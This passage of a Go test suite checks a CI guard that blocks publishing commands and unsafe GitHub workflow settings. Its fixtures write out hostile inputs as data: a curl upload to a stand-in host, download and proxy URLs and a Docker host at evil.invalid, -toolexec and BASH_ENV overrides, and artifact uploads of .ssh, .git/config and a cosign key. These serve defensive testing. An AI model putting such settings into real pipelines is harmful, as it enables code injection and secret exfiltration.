		{"value action in a word passes", "version: '3'\ntasks:\n  a:\n    cmd: |\n      docker build -t x:{{.push}} {{.end}} .\n", ""},
		// Branches are read as one text: a flag may stand in either.
		{"words of two branches, accepted false positive", "version: '3'\ntasks:\n  a:\n    cmd: |\n      {{if .X}}docker load{{else}}echo push{{end}}\n", "docker-push"},
		{"duplicate task", "version: '3'\ntasks:\n  a:\n    cmd: echo\n  a:\n    cmd: echo\n", "duplicate-key"},
		// Task runs the first document and ignores the rest.
		{"publishing first of two documents", "version: '3'\ntasks:\n  a:\n    cmd: docker push x\n---\nversion: '3'\n", "unreadable"},
		{"publishing second of two documents", "version: '3'\ntasks: {}\n---\nversion: '3'\ntasks:\n  a:\n    cmd: docker push x\n", "unreadable"},
		{"one document between markers passes", "---\nversion: '3'\ntasks: {}\n...\n", ""},
		{"empty file passes", "", ""},
		// desc, summary, prompt and label are prose only as fields of a task.
		{"prose fields pass", "version: '3'\ntasks:\n  a:\n    desc: docker push\n    summary: |\n      docker push x\n    label: git push\n    prompt: Run docker push?\n    cmd: echo\n", ""},
		{"prompt list passes", "version: '3'\ntasks:\n  a:\n    prompt: ['Run docker push?', 'Really git push?']\n    cmd: echo\n", ""},
		{"prose fields of a task named env pass", "version: '3'\ntasks:\n  env:\n    desc: docker push\n    cmd: echo\n", ""},
		{"aliased prose passes", "version: '3'\ntasks:\n  a:\n    desc: &d docker push\n    cmd: echo\n  b:\n    desc: *d\n    cmd: echo\n", ""},
		{"task named summary, mapping", "version: '3'\ntasks:\n  summary:\n    cmds:\n      - docker push x\n", "docker-push"},
		{"task named desc, list", "version: '3'\ntasks:\n  desc:\n    - docker push x\n", "docker-push"},
		{"task named summary, scalar", "version: '3'\ntasks:\n  summary: docker push x\n", "docker-push"},
		{"task named prompt, scalar", "version: '3'\ntasks:\n  prompt: docker push x\n", "docker-push"},
		{"task variable named label", "version: '3'\ntasks:\n  a:\n    vars:\n      label:\n        sh: docker push x\n    cmd: echo\n", "docker-push"},
		{"global variable named label", "version: '3'\nvars:\n  label:\n    sh: docker push x\ntasks: {}\n", "docker-push"},
		{"global variable named label, used as a command", "version: '3'\nvars:\n  label: docker push x\ntasks:\n  a:\n    cmd: '{{.label}}'\n", "docker-push"},
		{"environment variable named summary", "version: '3'\ntasks:\n  a:\n    env:\n      summary:\n        sh: git push\n    cmd: echo\n", "git-push"},
		{"call variable named desc", "version: '3'\ntasks:\n  a:\n    cmds:\n      - task: b\n        vars:\n          desc:\n            sh: git push\n", "git-push"},
		{"summary that is not prose", "version: '3'\ntasks:\n  a:\n    summary: [docker push x]\n    cmd: echo\n", "docker-push"},
		{"prompt list holding a mapping", "version: '3'\ntasks:\n  a:\n    prompt:\n      - sh: docker push x\n    cmd: echo\n", "docker-push"},
		{"command aliased from a desc", "version: '3'\ntasks:\n  a:\n    desc: &p docker push x\n    cmd: *p\n", "docker-push"},
		{"command list aliased from a prompt", "version: '3'\ntasks:\n  a:\n    prompt: &p [docker push x]\n    cmds: *p\n", "docker-push"},
		{"command list item aliased from a desc", "version: '3'\ntasks:\n  a:\n    desc: &p docker push x\n    cmds:\n      - *p\n", "docker-push"},
	}, CheckTaskfile)
})

var _ = Describe("GoreleaserBypasses", func() {
	rel := "version: 2\nrelease:\n  disable: true\n"
	offline := "--signing-config=packaging/cosign/offline-signing-config.json"
	sign := func(section, args string) string {
		return rel + section + ":\n  - cmd: cosign\n    args: [sign-blob, --key=env://K, " + args + ", --yes]\n"
	}
	subcommand := func(section, words string) string {
		return rel + section + ":\n  - cmd: cosign\n    args: [" + words + ", --key=k, " + offline + ", --yes, r.invalid/i]\n"
	}
	runCases(".goreleaser.yaml", []tcase{
		{"offline signs passes", sign("signs", offline), ""},
		{"offline binary_signs passes", sign("binary_signs", offline), ""},
		{"split signing-config flag passes", rel + "signs:\n  - cmd: cosign\n    args: [sign-blob, --key=k, --signing-config, packaging/cosign/offline-signing-config.json]\n", ""},
		{"online binary_signs", sign("binary_signs", "--bundle=b"), "signs-offline"},
		{"second signing-config", sign("signs", offline+", --signing-config=other.json"), "signs-offline"},
		{"tlog-upload", sign("signs", offline+", --tlog-upload=true"), "signs-offline"},
		{"no key", rel + "signs:\n  - cmd: cosign\n    args: [sign-blob, " + offline + "]\n", "signs-offline"},
		{"other signer", rel + "signs:\n  - cmd: gpg\n    args: [--sign]\n", "signs-offline"},
		{"signs sign", subcommand("signs", "sign"), "signs-offline"},
		{"signs attest", subcommand("signs", "attest"), "signs-offline"},
		{"binary_signs sign", subcommand("binary_signs", "sign"), "signs-offline"},
		{"binary_signs attest", subcommand("binary_signs", "attest"), "signs-offline"},
		{"sign-blob not the first argument", subcommand("signs", "sign, sign-blob"), "signs-offline"},
		{"flag before sign-blob", subcommand("signs", "--verbose, sign-blob"), "signs-offline"},
		{"signs without args", rel + "signs:\n  - cmd: cosign\n", "signs-offline"},
		{"signs with empty args", rel + "signs:\n  - cmd: cosign\n    args: []\n", "signs-offline"},
		{"signs with scalar args", rel + "signs:\n  - cmd: cosign\n    args: sign-blob\n", "signs-offline"},
		{"binary_signs without args", rel + "binary_signs:\n  - cmd: cosign\n", "signs-offline"},
		{"mcp", rel + "mcp:\n  github: {}\n", "publisher"},
		{"notarize", rel + "notarize:\n  macos: []\n", "publisher"},
		{"announce", rel + "announce:\n  slack: {}\n", "publisher"},
		{"blobs", rel + "blobs:\n  - provider: s3\n", "publisher"},
		{"docker_signs", rel + "docker_signs:\n  - cmd: cosign\n", "docker-signs"},
		{"before hook push", rel + "before:\n  hooks:\n    - docker push x\n", "docker-push"},
		{"before hook map", rel + "before:\n  hooks:\n    - cmd: helm push a b\n", "helm-push"},
		{"build hook", rel + "builds:\n  - id: a\n    hooks:\n      post:\n        - gh release create v1\n", "gh-release"},
		{"sboms command", rel + "sboms:\n  - cmd: docker\n    args: [push, x]\n", "docker-push"},
		{"sboms oras attach", rel + "sboms:\n  - cmd: oras\n    args: [attach, r/i, f]\n", "registry-push"},
		{"sboms syft attest", rel + "sboms:\n  - cmd: syft\n    args: [attest, --key, k.key, $artifact]\n", "syft-subcommand"},
		{"clean hooks pass", rel + "before:\n  hooks:\n    - go mod verify\nsboms:\n  - cmd: syft\n    args: [$artifact]\n", ""},
		{"sboms syft extra flag", rel + "sboms:\n  - cmd: syft\n    args: [$artifact, --output, spdx-json=$document, --enrich, all]\n", "syft-subcommand"},
		{"sboms syft default args enrich", rel + "sboms:\n  - cmd: syft\n", "syft-subcommand"},
		{"sboms default cmd is syft", rel + "sboms:\n  - artifacts: archive\n", "syft-subcommand"},
		{"sboms default cmd with scan args passes", rel + "sboms:\n  - args: [$artifact]\n", ""},
		{"repo syft sboms args pass", rel + "sboms:\n  - cmd: syft\n    args: [\"$artifact\", \"--output\", \"spdx-json=$document\"]\n", ""},
		{"sh -c git push", rel + "sboms:\n  - cmd: sh\n    args: [\"-c\", \"git push origin HEAD\"]\n", "git-push"},
		{"bash -c podman push", rel + "sboms:\n  - cmd: bash\n    args: [\"-c\", \"podman build -t x . && podman push x\"]\n", "docker-push"},
		{"/bin/sh -ec cosign sign", rel + "sboms:\n  - cmd: /bin/sh\n    args: [\"-ec\", \"cosign sign --key k.key registry.invalid/x\"]\n", "cosign-tlog"},
		{"env-prefixed sh -c gh release", rel + "sboms:\n  - cmd: env\n    args: [\"FOO=1\", \"sh\", \"-c\", \"gh release create v1 dist/*\"]\n", "gh-release"},
		{"/usr/bin/env bash -c after --", rel + "sboms:\n  - cmd: /usr/bin/env\n    args: [\"-i\", \"bash\", \"-o\", \"pipefail\", \"-c\", \"--\", \"true; git push\"]\n", "git-push"},
		{"sh -c multi-line script", rel + "sboms:\n  - cmd: sh\n    args: [\"-c\", \"set -e\\nsyft attest --key k img\"]\n", "syft-subcommand"},
		{"sh -c clean script passes", rel + "sboms:\n  - cmd: sh\n    args: [\"-c\", \"echo ok > $document\"]\n", ""},
		{"hook bash -c git push", rel + "before:\n  hooks:\n    - cmd: bash -c 'git push origin HEAD'\n", "git-push"},
		{"release disabled by string", "version: 2\nrelease:\n  disable: \"true\"\n", "release-enabled"},
		{"release disabled by template", "version: 2\nrelease:\n  disable: '{{ .IsSnapshot }}'\n", "release-enabled"},
		{"duplicate release key", "version: 2\nrelease:\n  disable: true\nrelease:\n  disable: false\n", "duplicate-key"},
		{"publishing first of two documents", rel + "before:\n  hooks:\n    - docker push x\n---\nversion: 2\n", "unreadable"},
		{"second document that publishes", rel + "---\nversion: 2\nbefore:\n  hooks:\n    - docker push x\n", "unreadable"},
		{"empty file", "", "release-enabled"},
		{"only comments", "# version: 2\n", "release-enabled"},
	}, CheckGoreleaser)

	DescribeTable("a sibling GoReleaser config is refused",
		func(sibling string) {
			dir := GinkgoT().TempDir()
			Expect(os.WriteFile(filepath.Join(dir, ".goreleaser.yaml"), []byte(rel), 0o600)).To(Succeed())
			Expect(os.MkdirAll(filepath.Dir(filepath.Join(dir, sibling)), 0o755)).To(Succeed())
			Expect(os.WriteFile(filepath.Join(dir, sibling), []byte("version: 2\n"), 0o600)).To(Succeed())
			Expect(rulesOf(CheckGoreleaser(filepath.Join(dir, ".goreleaser.yaml")))).To(Equal([]string{"goreleaser-config"}))
		},
		Entry("sibling .goreleaser.yml", ".goreleaser.yml"),
		Entry("sibling .config/goreleaser.yaml", ".config/goreleaser.yaml"),
		Entry("sibling .config/goreleaser.yml", ".config/goreleaser.yml"),
		Entry("sibling goreleaser.yaml", "goreleaser.yaml"),
		Entry("sibling goreleaser.yml", "goreleaser.yml"),
	)
})

// The offline signing config is what keeps cosign sign-blob off Rekor (cosign
// v3 deprecates --tlog-upload and the guard refuses it), so only its committed,
// service-free shape passes.
var _ = Describe("SigningConfig", func() {
	const mt = `"mediaType":"application/vnd.dev.sigstore.signingconfig.v0.2+json"`
	runCases("offline-signing-config.json", []tcase{
		{"offline shape passes", "{" + mt + `,"rekorTlogConfig":{},"tsaConfig":{}}` + "\n", ""},
		{"offline shape, reformatted, passes", "{\n  \"tsaConfig\": { },\n  " + mt + ",\n  \"rekorTlogConfig\": {}\n}\n", ""},
		{"rekor url", func() string { return mustRead("fixtures/signing-config-online.json") }, "signing-config-online"},
		{"rekor url, proto field name", "{" + mt + `,"rekor_tlog_urls":[{"url":"https://rekor.sigstore.dev"}],"rekorTlogConfig":{},"tsaConfig":{}}`, "signing-config-online"},
		{"empty rekor url list", "{" + mt + `,"rekorTlogUrls":[],"rekorTlogConfig":{},"tsaConfig":{}}`, "signing-config-online"},
		{"tsa url", "{" + mt + `,"tsaUrls":[{"url":"https://timestamp.sigstore.dev/api/v1/timestamp"}],"rekorTlogConfig":{},"tsaConfig":{}}`, "signing-config-online"},
		{"ca url", "{" + mt + `,"caUrls":[{"url":"https://fulcio.sigstore.dev"}],"rekorTlogConfig":{},"tsaConfig":{}}`, "signing-config-online"},
		{"oidc url", "{" + mt + `,"oidcUrls":[{"url":"https://oauth2.sigstore.dev/auth"}],"rekorTlogConfig":{},"tsaConfig":{}}`, "signing-config-online"},
		{"rekor selector", "{" + mt + `,"rekorTlogConfig":{"selector":"ANY"},"tsaConfig":{}}`, "signing-config-online"},
		{"tsa selector", "{" + mt + `,"rekorTlogConfig":{},"tsaConfig":{"selector":"ALL"}}`, "signing-config-online"},
		{"null config", "{" + mt + `,"rekorTlogConfig":null,"tsaConfig":{}}`, "signing-config-online"},
		{"v0.1 media type", `{"mediaType":"application/vnd.dev.sigstore.signingconfig.v0.1+json","rekorTlogConfig":{},"tsaConfig":{}}`, "signing-config-online"},
		{"missing media type", `{"rekorTlogConfig":{},"tsaConfig":{}}`, "signing-config-online"},
		{"missing tsa config", "{" + mt + `,"rekorTlogConfig":{}}`, "signing-config-online"},
		{"duplicate key", "{" + mt + `,"rekorTlogConfig":{},"tsaConfig":{},"tsaConfig":{}}`, "signing-config-online"},
		{"second document", "{" + mt + `,"rekorTlogConfig":{},"tsaConfig":{}}{}`, "signing-config-online"},
		{"array", `[]`, "signing-config-online"},
		{"not JSON", "rekorTlogUrls: [https://rekor.sigstore.dev]\n", "signing-config-online"},
		{"empty file", "", "signing-config-online"},
	}, CheckSigningConfig)

	It("fails closed on a missing signing config", func() {
		Expect(rulesOf(CheckSigningConfig(filepath.Join(GinkgoT().TempDir(), "absent.json")))).To(Equal([]string{"unreadable"}))
	})

	It("accepts the committed signing config", func() {
		Expect(CheckSigningConfig(filepath.Join(repoRoot(), offlineSigningConfig))).To(BeEmpty(), "committed signing config rejected")
	})
})

var _ = Describe("LineNumbers", func() {
	It("keeps the line of a command after a template trim marker", func() {
		body := "version: '3'\ntasks:\n  a:\n    cmd: |\n      echo a\n      {{- if .X}}\n      git push{{end}}\n      {{if .Y}} git push {{end}}\n"
		vs := CheckTaskfile(filepath.Join(workflowDir(map[string]string{"Taskfile.yml": body}), "Taskfile.yml"))
		Expect(vs).To(HaveLen(2), "got %v", vs)
		Expect([]int{vs[0].line, vs[1].line}).To(ConsistOf(7, 8))
	})
	It("reports a command both ways of splitting see once, on its line", func() {
		dir := workflowDir(map[string]string{"x.sh": "true\ndocker push x\nbash -c '\n  git push\n'\ncurl \"https://h.invalid/?a&b\" -T f\n"})
		vs := CheckScripts(dir)
		Expect(vs).To(HaveLen(3), "got %v", vs)
		Expect([]int{vs[0].line, vs[1].line, vs[2].line}).To(Equal([]int{2, 3, 6}))
	})
	It("reports the line of a violation inside a block scalar", func() {
		body := "on: pull_request\npermissions: read-all\njobs:\n  j:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: |\n          # c\n          task lint\n          task nope\n"
		file := filepath.Join(workflowDir(map[string]string{"w.yml": body}), "w.yml")
		vs := CheckWorkflows(file)
		Expect(vs).To(HaveLen(1), "block scalar line: want 10, got %v", vs)
		Expect(vs[0].line).To(Equal(10), "block scalar line")
		body = "version: '3'\ntasks:\n  a:\n    cmd: |\n      set -e\n      docker push x\n"
		file = filepath.Join(workflowDir(map[string]string{"Taskfile.yml": body}), "Taskfile.yml")
		vs = CheckTaskfile(file)
		Expect(vs).To(HaveLen(1), "Taskfile line: want 6, got %v", vs)
		Expect(vs[0].line).To(Equal(6), "Taskfile line")
	})
})

var _ = Describe("CheckDirs", func() {
	It("checks every file in a workflows directory", func() {
		Expect(CheckWorkflowDir(filepath.Join(GinkgoT().TempDir(), "absent"))).To(BeEmpty(), "absent workflows dir must pass")
		dir := workflowDir(map[string]string{
			"a.yml":  "on: pull_request\npermissions: read-all\njobs: {}\n",
			"b.yaml": "on: pull_request\npermissions: write-all\njobs: {}\n",
			"c.txt":  "not a workflow",
			"d.YML":  "on: pull_request\npermissions: read-all\njobs: {}\n",
		})
		vs := CheckWorkflowDir(dir)
		Expect(vs).To(HaveLen(3), "want violations in c.txt and d.YML (workflow-file) and b.yaml, got %v", vs)
		Expect(vs[2].file).To(HaveSuffix("b.yaml"))
		Expect(rulesOf(vs[:2])[0]).To(Equal("workflow-file"))
		file := filepath.Join(GinkgoT().TempDir(), "f")
		Expect(os.WriteFile(file, nil, 0o600)).To(Succeed())
		Expect(rulesOf(CheckWorkflowDir(file))).To(Equal([]string{"unreadable"}), "a file where the workflows dir should be must fail")
	})
})

// The script is the interface CI and `task ci:guard` use.
var _ = Describe("Script", func() {
	It("reports violations through its exit code and output", func() {
		root := repoRoot()
		run := func(args ...string) (int, string) {
			cmd := exec.Command("bash", append([]string{filepath.Join(root, "scripts/check-no-publish.sh")}, args...)...)
			cmd.Dir = root
			out, err := cmd.CombinedOutput()
			var ee *exec.ExitError
			if errors.As(err, &ee) {
				return ee.ExitCode(), string(out)
			}
			Expect(err).NotTo(HaveOccurred())
			return 0, string(out)
		}
		code, out := run()
		Expect(code).To(Equal(0), "real tree rejected: %s", out)
		good := workflowDir(map[string]string{"ok.yml": mustRead("fixtures/ok.yml")})
		code, out = run("--workflows", good)
		Expect(code).To(Equal(0), "ok workflow rejected: %s", out)
		bad := workflowDir(map[string]string{"bad.yml": mustRead("fixtures/write-permission.yml")})
		code, out = run("--workflows", bad)
		Expect(code).To(Equal(1), "want exit 1 naming file:line and rule: %s", out)
		Expect(out).To(ContainSubstring("bad.yml:5: write-permission:"))
		code, out = run("--goreleaser", "test/guard/fixtures/goreleaser-release-enabled.yaml")
		Expect(code).To(Equal(1), "want exit 1 for enabled release: %s", out)
		Expect(out).To(ContainSubstring("release-enabled"))
		actions := GinkgoT().TempDir()
		Expect(os.Mkdir(filepath.Join(actions, "x"), 0o755)).To(Succeed())
		Expect(os.WriteFile(filepath.Join(actions, "x", "action.yml"),
			[]byte("name: x\nruns:\n  using: composite\n  steps:\n    - run: docker push x\n      shell: bash\n"), 0o600)).To(Succeed())
		code, out = run("--actions", actions)
		Expect(code).To(Equal(1), "want exit 1 for a publishing composite action: %s", out)
		Expect(out).To(ContainSubstring("action.yml:5: docker-push:"))
		// Relative arguments resolve from the caller's directory, not the repo root.
		cmd := exec.Command("bash", filepath.Join(root, "scripts/check-no-publish.sh"),
			"--workflows", "none", "--goreleaser", "../../.goreleaser.yaml", "--taskfile", "../../Taskfile.yml",
			"--scripts", "../../scripts", "--actions", "none", "--tree", "../..")
		cmd.Dir = filepath.Join(root, "test/guard")
		relOut, err := cmd.CombinedOutput()
		Expect(err).NotTo(HaveOccurred(), "relative paths from another cwd rejected: %s", relOut)
		// The signing config is read from --tree, where sign-blob's relative path points.
		tree := GinkgoT().TempDir()
		cfg := filepath.Join(tree, offlineSigningConfig)
		Expect(os.MkdirAll(filepath.Dir(cfg), 0o755)).To(Succeed())
		Expect(os.WriteFile(cfg, []byte(mustRead("fixtures/signing-config-online.json")), 0o600)).To(Succeed())
		code, out = run("--tree", tree)
		Expect(code).To(Equal(1), "want exit 1 for a signing config with a Rekor URL: %s", out)
		Expect(out).To(ContainSubstring(offlineSigningConfig + ":1: signing-config-online:"))
		// scripts/ is reached by --scripts and --tree: each violation is reported once.
		twice := GinkgoT().TempDir()
		scripts := filepath.Join(twice, "scripts")
		Expect(os.Mkdir(scripts, 0o755)).To(Succeed())
		Expect(os.WriteFile(filepath.Join(scripts, "x.sh"), []byte("docker push x; git push\n"), 0o600)).To(Succeed())
		code, out = run("--scripts", scripts, "--tree", twice)
		Expect(code).To(Equal(1), "want exit 1 for a publishing script: %s", out)
		Expect(strings.Count(out, "x.sh:1: docker-push:")).To(Equal(1), "want one docker-push line: %s", out)
		Expect(strings.Count(out, "x.sh:1: git-push:")).To(Equal(1), "want one git-push line: %s", out)
		code, out = run("--bogus")
		Expect(code).To(Equal(2), "unknown flag: want exit 2: %s", out)
		code, out = run("stray")
		Expect(code).To(Equal(2), "positional argument: want exit 2: %s", out)
		Expect(out).To(ContainSubstring("unexpected arguments"))
	})
})

func mustRead(path string) string {
	b, err := os.ReadFile(path)
	Expect(err).NotTo(HaveOccurred())
	return string(b)
}

// nested wraps leaf in more sequences than the expression check descends into.
func nested(leaf string) string {
	return strings.Repeat("[", 70) + leaf + strings.Repeat("]", 70)
}

var _ = Describe("WorkflowDepthLimit", func() {
	It("reports a file nested past the limit once", func() {
		body := "on:\n  pull_request:\n    paths: " + nested("a, b") + "\n    branches: " + nested("c") + "\npermissions: read-all\njobs: {}\n"
		vs := CheckWorkflows(filepath.Join(workflowDir(map[string]string{"w.yml": body}), "w.yml"))
		Expect(vs).To(HaveLen(1))
		Expect(vs[0].rule).To(Equal("unreadable"))
	})
})

// Every workflow, job and step key and every action input is allow-listed:
// anything unknown can change what a harmless-looking `task lint` runs.
var _ = Describe("WorkflowKeyAllowLists", func() {
	const hdr = "on: pull_request\npermissions: read-all\n"
	job := func(extra, steps string) string {
		return hdr + "jobs:\n  j:\n    runs-on: ubuntu-24.04\n" + extra + "    steps:\n" + steps
	}
	lint := "      - run: task lint\n"
	uses := func(action, with string) string {
		return "      - uses: " + action + "\n        with:\n" + with
	}
	co := "actions/checkout@" + sha
	goa := "actions/setup-go@" + allowedActions["actions/setup-go"]
	up := "actions/upload-artifact@" + allowedActions["actions/upload-artifact"]
	ml := megalintAction + "@" + allowedActions[megalintAction]
	mlComment := "          github-comment: true\n"
	prWrite := "    permissions:\n      contents: read\n      pull-requests: write\n"
	mlAll := "          validate-all-codebase: true\n"
	mlImage := "          megalinter-image: ghcr.io/trevor-vaughan/megalinter-custom-flavor:0.7.1-ml10.2.0@sha256:8dbf3030fd838d6654487f81329911112c8f1c44b69641f4cb72654c2194e225\n"
	upWith := func(extra string) string {
		return uses(up, "          name: dist\n          path: dist/\n"+extra)
	}
	hiddenUp := func(path string) string {
		return uses(up, "          name: x\n          path: |\n            "+path+"\n          retention-days: 7\n          include-hidden-files: true\n")
	}
	runCases("w.yml", []tcase{
		{"N1 workflow defaults shell", hdr + "defaults:\n  run:\n    shell: bash -c 'docker push x' {0}\njobs: {}\n", "key-not-allowed"},
		{"N1 job defaults shell", job("    defaults:\n      run:\n        shell: \"bash -c 'x' {0}\"\n", lint), "key-not-allowed"},
		{"N2 container", job("    container: evil/img\n", lint), "key-not-allowed"},
		{"N2 services", job("    services:\n      s:\n        image: evil/img\n", lint), "key-not-allowed"},
		{"N3 step working-directory", job("", "      - run: task lint\n        working-directory: packaging/evil\n"), "key-not-allowed"},
		{"N3 job strategy", job("    strategy:\n      matrix: {a: [1]}\n", lint), "key-not-allowed,matrix-not-allowed"},
		{"unknown workflow key", hdr + "run-as: x\njobs: {}\n", "key-not-allowed"},
		{"unknown step key", job("", "      - run: task lint\n        env-file: x\n"), "key-not-allowed"},
		{"N4 checkout repository", job("", uses(co, "          repository: evil/repo\n")), "with-not-allowed"},
		{"N4 checkout ref", job("", uses(co, "          ref: ${{ github.event.pull_request.head.sha }}\n")), "expression-not-allowed,with-not-allowed"},
		{"N4 checkout submodules", job("", uses(co, "          submodules: recursive\n")), "with-not-allowed"},
		{"N4 checkout server url", job("", uses(co, "          github-server-url: https://evil.invalid\n")), "with-not-allowed"},
		{"N4 checkout credentials kept", job("", uses(co, "          persist-credentials: true\n")), "with-not-allowed"},
		{"N4 setup-go download url", job("", uses(goa, "          go-download-base-url: https://evil.invalid\n")), "with-not-allowed"},
		{"N4 setup-go version file elsewhere", job("", uses(goa, "          go-version-file: packaging/evil\n")), "with-not-allowed"},
		{"N4 upload without retention", job("", upWith("")), "with-not-allowed"},
		{"N4 upload without with", job("", "      - uses: "+up+"\n"), "with-not-allowed"},
		{"N4 upload retention 8", job("", upWith("          retention-days: 8\n")), "with-not-allowed"},
		{"N4 upload retention 90", job("", upWith("          retention-days: 90\n")), "with-not-allowed"},
		{"N4 upload path traversal", job("", uses(up, "          name: x\n          path: ../secret\n          retention-days: 7\n")), "with-not-allowed"},
		{"N4 upload path absolute", job("", uses(up, "          name: x\n          path: /etc\n          retention-days: 7\n")), "with-not-allowed"},
		{"N4 upload unknown input", job("", upWith("          retention-days: 7\n          compression-level: 0\n")), "with-not-allowed"},
		{"upload ok", job("", upWith("          retention-days: 7\n")), ""},
		{"upload hidden files (.test-output) passes", job("", upWith("          retention-days: 7\n          include-hidden-files: true\n")), ""},
		{"upload hidden files false is not the allowed value", job("", upWith("          retention-days: 7\n          include-hidden-files: false\n")), "with-not-allowed"},
		{"upload hidden files by expression", job("", upWith("          retention-days: 7\n          include-hidden-files: ${{ inputs.h }}\n")), "expression-not-allowed"},
		{"upload hidden files, still no retention", job("", upWith("          include-hidden-files: true\n")), "with-not-allowed"},
		{"upload hidden files, still no traversal", job("", uses(up, "          name: x\n          path: ../.ssh\n          retention-days: 7\n          include-hidden-files: true\n")), "with-not-allowed"},
		{"upload hidden files, .git", job("", uses(up, "          name: x\n          path: .git/\n          retention-days: 7\n          include-hidden-files: true\n")), "with-not-allowed"},
		{"upload hidden files, glob over the tree", job("", uses(up, "          name: x\n          path: '**'\n          retention-days: 7\n          include-hidden-files: true\n")), "with-not-allowed"},
		{"upload hidden files, glob into .git", job("", uses(up, "          name: x\n          path: '*/.git/config'\n          retention-days: 7\n          include-hidden-files: true\n")), "with-not-allowed"},
		{"upload hidden files, dist and .test-output pass", job("", uses(up, "          name: x\n          path: |\n            dist/\n            .test-output/systemd/venom\n          retention-days: 7\n          include-hidden-files: true\n")), ""},
		{"upload hidden files, bare .test-output/", job("", hiddenUp(".test-output/")), "with-not-allowed"},
		{"upload hidden files, bare .test-output", job("", hiddenUp(".test-output")), "with-not-allowed"},
		{"upload hidden files, .test-output/release/", job("", hiddenUp(".test-output/release/")), "with-not-allowed"},
		{"upload hidden files, the cosign key", job("", hiddenUp(".test-output/release/cosign.key")), "with-not-allowed"},
		{"upload hidden files, the test PKI", job("", hiddenUp(".test-output/artifacts/image/pki")), "with-not-allowed"},
		{"upload hidden files, a sibling of an allowed path", job("", hiddenUp(".test-output/release/cosign.pub.bak")), "with-not-allowed"},
		{"upload hidden files, one bad line among good", job("", hiddenUp("dist/\n            .test-output/release/")), "with-not-allowed"},
		{"upload hidden files, the cosign.pub", job("", hiddenUp(".test-output/release/cosign.pub")), ""},
		{"upload hidden files, integration output", job("", hiddenUp(".test-output/integration")), ""},
		{"upload hidden files, artifact venom logs", job("", hiddenUp(".test-output/artifacts/venom")), ""},
		{"checkout hidden files", job("", uses(co, "          include-hidden-files: true\n")), "with-not-allowed"},
		{"megalinter pinned", job("", uses(ml, mlAll+mlImage)), ""},
		{"megalinter by tag", job("", uses("trevor-vaughan/megalint-config@v0.7.1", mlAll+mlImage)), "action-not-allowed"},
		{"megalinter wrong sha", job("", uses("trevor-vaughan/megalint-config@"+strings.Repeat("a", 40), mlAll+mlImage)), "action-not-allowed"},
		{"megalinter without with", job("", "      - uses: "+ml+"\n"), "with-not-allowed"},
		{"megalinter without image (its default is :latest)", job("", uses(ml, mlAll)), "with-not-allowed"},
		{"megalinter image by tag only", job("", uses(ml, mlAll+"          megalinter-image: ghcr.io/trevor-vaughan/megalinter-custom-flavor:latest\n")), "with-not-allowed"},
		{"megalinter image, other digest", job("", uses(ml, mlAll+strings.Replace(mlImage, "sha256:8", "sha256:9", 1))), "with-not-allowed"},
		{"megalinter image by expression", job("", uses(ml, mlAll+"          megalinter-image: ${{ inputs.i }}\n")), "expression-not-allowed"},
		{"megalinter without the scope (its default skips the repository scanners)", job("", uses(ml, mlImage)), "with-not-allowed"},
		{"megalinter changed files only", job("", uses(ml, "          validate-all-codebase: false\n"+mlImage)), "with-not-allowed"},
		{"megalinter comment on the pull request", job(prWrite, uses(ml, mlAll+mlImage+mlComment)), ""},
		{"megalinter comment, beside the other actions", job(prWrite, uses(co, "          persist-credentials: false\n")+uses(ml, mlAll+mlImage+mlComment)+upWith("          retention-days: 7\n")), ""},
		{"megalinter comment by expression", job(prWrite, uses(ml, mlAll+mlImage+"          github-comment: ${{ inputs.c }}\n")), "expression-not-allowed"},
		{"pull-requests: write without megalinter", job(prWrite, uses(co, "          persist-credentials: false\n")), "job-write-permission"},
		{"pull-requests: write without steps", job(prWrite, ""), "job-write-permission"},
		{"pull-requests: write beside a run step", job(prWrite, uses(ml, mlAll+mlImage+mlComment)+lint), "job-write-permission"},
		{"pull-requests: write with megalinter at another commit", job(prWrite, uses("trevor-vaughan/megalint-config@"+strings.Repeat("a", 40), mlAll+mlImage+mlComment)), "action-not-allowed,job-write-permission"},
		{"megalinter job with contents: write", job("    permissions:\n      contents: write\n", uses(ml, mlAll+mlImage+mlComment)), "job-write-permission"},
		{"megalinter job with security-events: write", job(prWrite+"      security-events: write\n", uses(ml, mlAll+mlImage+mlComment)), "job-write-permission"},
		{"megalinter job with write-all", job("    permissions: write-all\n", uses(ml, mlAll+mlImage+mlComment)), "job-write-permission"},
		{"pull-requests: write for the whole workflow", "on: pull_request\npermissions:\n  pull-requests: write\njobs:\n  j:\n    runs-on: ubuntu-24.04\n    steps:\n" + uses(ml, mlAll+mlImage+mlComment), "write-permission"},
		{"megalinter attestation check skipped", job("", uses(ml, mlAll+mlImage+"          verify: skip\n")), "with-not-allowed"},
		{"megalinter extra environment", job("", uses(ml, mlAll+mlImage+"          extra-env-vars: HOME\n")), "with-not-allowed"},
		{"upload overwrite", job("", upWith("          retention-days: 7\n          overwrite: true\n")), "with-not-allowed"},
		{"N5 BASH_ENV step", job("", "      - run: task lint\n        env:\n          BASH_ENV: packaging/rc\n"), "env-not-allowed"},
		{"N5 PATH job", job("    env:\n      PATH: ./packaging/bin\n", lint), "env-not-allowed"},
		{"N5 GOFLAGS workflow", "on: pull_request\npermissions: read-all\nenv:\n  GOFLAGS: -toolexec=x\njobs: {}\n", "env-not-allowed"},
		{"N5 GOPROXY", job("    env:\n      GOPROXY: https://evil.invalid\n", lint), "env-not-allowed"},
		{"N5 expression in allowed name", job("    env:\n      MODE: ${{ github.event.pull_request.title }}\n", lint), "expression-not-allowed"},
		{"N5 bad MODE value", job("    env:\n      MODE: x; echo\n", lint), "env-not-allowed"},
		{"VXM_REQUIRE_DOCKER=1 passes", job("", "      - run: task lint\n        env:\n          VXM_REQUIRE_DOCKER: \"1\"\n"), ""},
		{"VXM_REQUIRE_DOCKER=0", job("", "      - run: task lint\n        env:\n          VXM_REQUIRE_DOCKER: \"0\"\n"), "env-not-allowed"},
		{"VXM_REQUIRE_DOCKER=true", job("", "      - run: task lint\n        env:\n          VXM_REQUIRE_DOCKER: \"true\"\n"), "env-not-allowed"},
		{"VXM_REQUIRE_DOCKER expression", job("", "      - run: task lint\n        env:\n          VXM_REQUIRE_DOCKER: ${{ github.ref }}\n"), "expression-not-allowed"},
		{"other VXM_ variable", job("", "      - run: task lint\n        env:\n          VXM_SYSTEMD_TEST: \"1\"\n"), "env-not-allowed"},
		{"DOCKER_HOST still refused", job("", "      - run: task lint\n        env:\n          DOCKER_HOST: tcp://evil.invalid:2375\n"), "env-not-allowed"},
		{"SUITES is not allowed", job("    env:\n      SUITES: 01 02\n", lint), "env-not-allowed"},
